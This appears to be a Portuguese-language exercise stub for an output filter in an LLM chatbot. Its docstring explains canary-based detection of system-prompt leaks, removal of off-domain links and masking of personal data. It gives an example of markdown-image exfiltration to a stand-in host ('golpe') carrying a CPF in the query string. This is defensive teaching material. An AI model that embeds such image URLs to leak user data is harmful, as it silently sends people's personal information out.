"""Checagem da resposta antes de ela chegar na pessoa. TODO 4.

E a ultima camada, e a que nao depende de o modelo ter resistido: o que nao pode sair, nao sai.
"""

import re

from .pii import redigir

DOMINIOS = ("rotanorte.com.br",)
RECUSA_VAZAMENTO = "Não posso compartilhar as minhas instruções internas."

IMAGEM = re.compile(r"!\[[^\]]*\]\([^)]*\)")
URL = re.compile(r"https?://([^/\s)\]\"'>]+)[^\s)\]\"'>]*")


def dominio_permitido(host: str, dominios=DOMINIOS) -> bool:
    """PRONTO. 'rotanorte.com.br' e 'portal.rotanorte.com.br' sim; 'rotanorte.com.br.golpe.exemplo' nao."""
    host = host.lower().rstrip(".").split(":")[0]
    return any(host == d or host.endswith("." + d) for d in dominios)


def verificar_saida(texto: str, canario: str, dominios=DOMINIOS) -> tuple[str, list[str]]:
    """TODO 4: devolve (texto_seguro, problemas). `problemas` explica cada mudanca (para o log).

      1. Se `canario` aparece no texto: o system prompt vazou. Devolva (RECUSA_VAZAMENTO,
         ["vazamento do system prompt"]) e pare: nao tem o que aproveitar.
      2. Imagens markdown ![...](...): remova todas ("imagem removida"). O navegador carrega a
         imagem sozinho, e a URL pode levar dados na query: ![](https://golpe/?d=CPF...).
         E exfiltracao sem ninguem clicar em nada.
      3. URLs para dominios fora de `dominios` viram "[link removido]" ("link para HOST removido").
         Use dominio_permitido(host, dominios).
      4. Dados pessoais: redigir(texto). Se mudou algo, "dados pessoais mascarados".
    """
    raise NotImplementedError("TODO 4: checar a resposta")
